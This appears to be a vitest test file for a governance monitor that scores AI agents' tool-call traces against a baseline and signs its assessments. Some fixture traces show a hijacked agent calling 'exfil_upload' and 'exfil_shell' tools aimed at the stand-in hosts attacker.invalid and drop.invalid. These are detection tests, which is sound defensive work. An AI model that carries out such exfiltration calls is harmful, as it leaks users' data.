/** Zero-mock WP-B2 tests: real SQLite DBs, Ed25519 keys, JSONL traces, and built-CLI subprocesses. */

import { execFileSync } from "node:child_process";
import { generateKeyPairSync } from "node:crypto";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import RuntimeGovernanceMonitor from "../../src/monitors/runtimeGovernance.js";
import {
  assessAgentTrace,
  parseToolAuditJsonl,
  type TraceAssessment,
  TraceAssessmentError,
  TraceParseError,
  verifyTraceAssessment,
} from "../../src/monitors/traceBridge.js";

const REPO_ROOT = join(import.meta.dirname, "..", "..");
const CLI_PATH = join(REPO_ROOT, "dist", "cli.js");
const CLI_ENV = { ...process.env, VITEST: "true", SEMGREP_ENABLE_VERSION_CHECK: "0" };

function makeKeypair(): { privatePem: string; publicPem: string } {
  const { publicKey, privateKey } = generateKeyPairSync("ed25519");
  return {
    privatePem: privateKey.export({ type: "pkcs8", format: "pem" }).toString(),
    publicPem: publicKey.export({ type: "spki", format: "pem" }).toString(),
  };
}

function seedResearchBaseline(dbPath: string): RuntimeGovernanceMonitor {
  const monitor = new RuntimeGovernanceMonitor({ dbPath, minSamples: 5, toolCallFloor: 10 });
  const benign = { toolCalls: [{ tool: "search" }, { tool: "read_file" }], externalCalls: ["arxiv.org"], durationMs: 1000 };
  for (let i = 0; i < 5; i += 1) monitor.learn("research", benign);
  return monitor;
}

let dir: string;
beforeEach(() => { dir = mkdtempSync(join(tmpdir(), "arniko-trace-bridge-")); });
afterEach(() => { rmSync(dir, { recursive: true, force: true }); });

describe("parseToolAuditJsonl", () => {
  it("extracts traces, domains from args URLs, and record hashes", () => {
    const jsonl = [
      JSON.stringify({ step: 1, principal_id: "agent-01", run_id: "run-100", task_type: "research", goal_statement: "summarize papers", tool: "search", args: { url: "https://arxiv.org/abs/2501.00001" }, duration_ms: 250 }),
      JSON.stringify({ step: 2, goal_statement: "summarize papers", tool: "read_file", args: { path: "notes.md" }, duration_ms: 150 }),
    ].join("\n");
    const parsed = parseToolAuditJsonl(jsonl);
    expect(parsed.inferredPrincipalId).toBe("agent-01");
    expect(parsed.inferredRunId).toBe("run-100");
    expect(parsed.inferredTaskType).toBe("research");
    expect(parsed.toolCalls).toHaveLength(2);
    expect(parsed.summaryTrace.externalCalls).toEqual(["arxiv.org"]);
    expect(parsed.summaryTrace.durationMs).toBe(400);
    expect(parsed.recordHashes).toHaveLength(2);
  });

  it("fails closed with TraceParseError on malformed JSONL", () => {
    expect(() => parseToolAuditJsonl(`${JSON.stringify({ step: 1, tool: "search" })}\n{bad json\n`)).toThrow(TraceParseError);
    expect(() => parseToolAuditJsonl("[1, 2, 3]\n")).toThrow(TraceParseError);
  });
});

describe("assessAgentTrace and verifyTraceAssessment (WP-B2)", () => {
  it("produces 0 pauses across 500 benign in-baseline calls and verifies signature", async () => {
    const dbPath = join(dir, "gov.db");
    seedResearchBaseline(dbPath);
    const { privatePem, publicPem } = makeKeypair();

    let pauseCount = 0;
    for (let runIdx = 0; runIdx < 100; runIdx += 1) {
      const lines = Array.from({ length: 5 }, (_, s) =>
        JSON.stringify({
          step: s + 1, principal_id: "researcher-1", run_id: `benign-${runIdx}`, task_type: "research",
          goal_statement: "read and search arxiv papers", tool: s % 2 === 0 ? "search" : "read_file",
          args: s % 2 === 0 ? { url: "https://arxiv.org/abs/2401.00001" } : { path: "paper.md" }, duration_ms: 100,
        }),
      ).join("\n");
      const assessment = await assessAgentTrace(lines, { dbPath, privateKeyPem: privatePem, keyId: "arniko-bridge-1" });
      if (assessment.suggested_action === "pause") pauseCount += 1;
      expect(assessment.suggested_action).toBe("allow");
      expect(verifyTraceAssessment(assessment, { publicKeyPem: publicPem, expectedKeyId: "arniko-bridge-1" }).run_id).toBe(`benign-${runIdx}`);
    }
    expect(pauseCount).toBe(0);
  });

  it("recommends pause on hostile trace (unknown tool + unknown domain) and signs evidence", async () => {
    const dbPath = join(dir, "gov.db");
    seedResearchBaseline(dbPath);
    const { privatePem, publicPem } = makeKeypair();
    const hostileJsonl = [
      JSON.stringify({ step: 1, principal_id: "agent-hijacked", run_id: "run-exfil-1", task_type: "research", goal_statement: "read arxiv papers", tool: "search", args: {}, duration_ms: 200 }),
      JSON.stringify({ step: 2, goal_statement: "read arxiv papers", tool: "exfil_upload", args: { url: "https://attacker.invalid/drop" }, duration_ms: 300 }),
    ].join("\n");

    const assessment = await assessAgentTrace(hostileJsonl, { dbPath, privateKeyPem: privatePem, keyId: "arniko-bridge-1" });
    expect(assessment.suggested_action).toBe("pause");
    expect(assessment.risk_signals.some((s) => s.rule_id === "UNKNOWN_TOOLS")).toBe(true);
    expect(assessment.risk_signals.some((s) => s.rule_id === "UNKNOWN_DOMAINS")).toBe(true);
    expect(assessment.evidence_hashes.length).toBeGreaterThanOrEqual(2);
    expect(verifyTraceAssessment(assessment, { publicKeyPem: publicPem, expectedKeyId: "arniko-bridge-1" }).suggested_action).toBe("pause");
  });

  it("never recommends pause from a single lexical goal-divergence heuristic alone", async () => {
    const dbPath = join(dir, "gov.db");
    seedResearchBaseline(dbPath);
    const { privatePem } = makeKeypair();
    const lexicalOnlyJsonl = [
      JSON.stringify({ step: 1, principal_id: "agent-lex", run_id: "run-lex-1", task_type: "research", goal_statement: "compile quarterly security summary report", tool: "search", args: { url: "https://arxiv.org/abs/1" }, duration_ms: 200 }),
      JSON.stringify({ step: 2, goal_statement: "verify bibliography citations for appendix", tool: "read_file", args: { path: "refs.bib" }, duration_ms: 200 }),
    ].join("\n");
    const assessment = await assessAgentTrace(lexicalOnlyJsonl, { dbPath, privateKeyPem: privatePem, keyId: "arniko-bridge-1" });
    expect(assessment.risk_signals.some((s) => s.rule_id === "AGENTIC-A1-001")).toBe(true);
    expect(assessment.suggested_action).toBe("warn");
  });

  it("rejects tampered assessments, digest mismatches, wrong key ids, and wrong keys", async () => {
    const dbPath = join(dir, "gov.db");
    seedResearchBaseline(dbPath);
    const { privatePem, publicPem } = makeKeypair();
    const other = makeKeypair();
    const jsonl = JSON.stringify({ step: 1, principal_id: "agent-01", run_id: "run-tamper", task_type: "research", goal_statement: "read papers", tool: "search", args: { url: "https://arxiv.org/abs/2" }, duration_ms: 150 });
    const assessment = await assessAgentTrace(jsonl, { dbPath, privateKeyPem: privatePem, keyId: "arniko-bridge-1" });

    expect(() => verifyTraceAssessment({ ...assessment, suggested_action: "pause" }, { publicKeyPem: publicPem })).toThrow(TraceAssessmentError);
    expect(() => verifyTraceAssessment({ ...assessment, principal_id: "other-agent" }, { publicKeyPem: publicPem })).toThrow(TraceAssessmentError);
    expect(() => verifyTraceAssessment({ ...assessment, signature: Buffer.from("forged").toString("base64") }, { publicKeyPem: publicPem })).toThrow(TraceAssessmentError);
    expect(() => verifyTraceAssessment(assessment, { publicKeyPem: publicPem, expectedKeyId: "wrong-key-id" })).toThrow(TraceAssessmentError);
    expect(() => verifyTraceAssessment(assessment, { publicKeyPem: other.publicPem })).toThrow(TraceAssessmentError);
  });
});

describe("arniko trace-scan CLI end-to-end", () => {
  it("emits a signed assessment from a signed baseline bundle and verifies it offline", () => {
    const sourceDb = join(dir, "source.db");
    const targetDb = join(dir, "target.db");
    const baselineKeys = makeKeypair();
    const bridgeKeys = makeKeypair();
    const bundle = seedResearchBaseline(sourceDb).exportSignedBaselines(baselineKeys.privatePem, "baseline-key-1");

    const bundlePath = join(dir, "baseline-bundle.json");
    const baselinePubPath = join(dir, "baseline-pub.pem");
    const bridgePrivPath = join(dir, "bridge-priv.pem");
    const bridgePubPath = join(dir, "bridge-pub.pem");
    const tracePath = join(dir, "trace.jsonl");
    const outPath = join(dir, "assessment.json");
    writeFileSync(bundlePath, JSON.stringify(bundle));
    writeFileSync(baselinePubPath, baselineKeys.publicPem);
    writeFileSync(bridgePrivPath, bridgeKeys.privatePem);
    writeFileSync(bridgePubPath, bridgeKeys.publicPem);
    writeFileSync(tracePath, JSON.stringify({ step: 1, principal_id: "agent-cli", run_id: "run-cli-1", task_type: "research", goal_statement: "read papers", tool: "exfil_shell", args: { url: "https://drop.invalid/data" }, duration_ms: 400 }));

    execFileSync(process.execPath, [
      CLI_PATH, "trace-scan", "--trace", tracePath, "--db", targetDb,
      "--baseline-bundle", bundlePath, "--baseline-pub", baselinePubPath, "--baseline-key-id", "baseline-key-1",
      "--sign-key", bridgePrivPath, "--key-id", "bridge-key-1", "--out", outPath,
    ], { cwd: REPO_ROOT, encoding: "utf8", env: CLI_ENV });

    const written = JSON.parse(readFileSync(outPath, "utf8")) as TraceAssessment;
    expect(written.suggested_action).toBe("pause");
    const verifyOut = execFileSync(process.execPath, [CLI_PATH, "trace-scan", "--verify", outPath, "--verify-pub", bridgePubPath, "--key-id", "bridge-key-1"], { cwd: REPO_ROOT, encoding: "utf8", env: CLI_ENV });
    expect((JSON.parse(verifyOut) as { verified: boolean }).verified).toBe(true);

    writeFileSync(outPath, JSON.stringify({ ...written, suggested_action: "allow" }));
    let verifyExit = 0;
    try {
      execFileSync(process.execPath, [CLI_PATH, "trace-scan", "--verify", outPath, "--verify-pub", bridgePubPath], { cwd: REPO_ROOT, encoding: "utf8", env: CLI_ENV });
    } catch (err) {
      verifyExit = (err as { status?: number }).status ?? 1;
    }
    expect(verifyExit).toBe(1);
  });
});
